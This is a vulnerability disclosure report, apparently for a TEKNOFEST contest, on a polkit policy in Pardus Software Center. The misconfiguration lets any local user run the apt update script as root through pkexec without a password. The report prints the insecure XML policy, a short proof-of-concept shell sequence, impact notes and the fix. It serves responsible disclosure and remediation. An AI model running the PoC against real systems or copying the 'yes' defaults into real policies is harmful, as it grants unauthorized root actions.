# Software Center — AutoAptUpdate PolicyKit Authentication Bypass

| | |
|---|---|
| **Application** | Pardus Software Center (`pardus-software`) |
| **Component** | `tr.org.pardus.pkexec.pardus-software.policy` → `...autoaptupdateaction` |
| **Vulnerability** | `allow_active`/`allow_inactive` set to `yes` → unauthenticated local users run `apt update` as root |
| **CWE** | CWE-862 (Missing Authorization), CWE-285 (Improper Authorization) |
| **Severity** | Medium |
| **CVSS 3.1** | 5.3 — `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:L` |
| **Target** | Pardus GNU/Linux 25 ("yirmibes"), `pardus-software` |
| **Status** | Reported via the official TEKNOFEST contest channel |
| **Discovered** | 2026-06-23 |

## Summary

In the Software Center polkit policy, the `pardus-software-autoaptupdateaction` action
sets `allow_active` and `allow_inactive` to `yes`:

```xml
<defaults>
  <allow_any>auth_admin</allow_any>
  <allow_inactive>yes</allow_inactive>   <!-- no authentication -->
  <allow_active>yes</allow_active>        <!-- no authentication -->
</defaults>
```

So **any** local user — even one not in the `sudo`/`admin` group — can run
`AutoAptUpdate.py` (which performs `apt update`) as root, with no password. The same
`yes` on `allow_inactive` means inactive sessions, services and cron jobs can trigger
it too. Every **other** action in the same policy file already uses
`auth_admin`/`auth_admin_keep`; only this one is misconfigured — a configuration
inconsistency.

## Proof of concept

```bash
sudo useradd -m -s /bin/bash tester   # NOT in sudo group
su - tester
id                                     # groups=...(tester)  — no sudo/admin
pkexec /usr/share/pardus/pardus-software/src/AutoAptUpdate.py
echo $?                                # 0 — ran as root, no password asked
```

Running the script **directly** (`python3 .../AutoAptUpdate.py`) gives
`Permission denied` — proving it is the polkit policy that bypasses authentication.
See [`poc/polkit-auth-bypass.sh`](poc/polkit-auth-bypass.sh).

### Evidence

| File | Shows |
|------|-------|
| [`00-system-info-pardus25.png`](evidence/00-system-info-pardus25.png) | Target: Pardus 25 ("yirmibes") |
| [`01-user-not-in-sudo-and-policy.png`](evidence/01-user-not-in-sudo-and-policy.png) | `tester` not in sudo + the `allow_active>yes` policy |
| [`02-pkexec-runs-as-root.png`](evidence/02-pkexec-runs-as-root.png) | `pkexec` runs the action as root, no prompt |
| [`03-pkexec-vs-direct-comparison.png`](evidence/03-pkexec-vs-direct-comparison.png) | Direct run = Permission denied (proves the bypass) |

## Impact

- Privilege-separation violation: non-admin users execute a root action.
- Information disclosure (installed packages via apt cache) and a foothold for
  chained attacks (malicious repo manipulation, DoS).

## Recommended fix

Set the action to `auth_admin`, matching the rest of the file — see
[`code/fixed.policy.xml`](code/fixed.policy.xml) vs
[`code/vulnerable.policy.xml`](code/vulnerable.policy.xml):

```xml
<allow_inactive>auth_admin</allow_inactive>
<allow_active>auth_admin</allow_active>
```
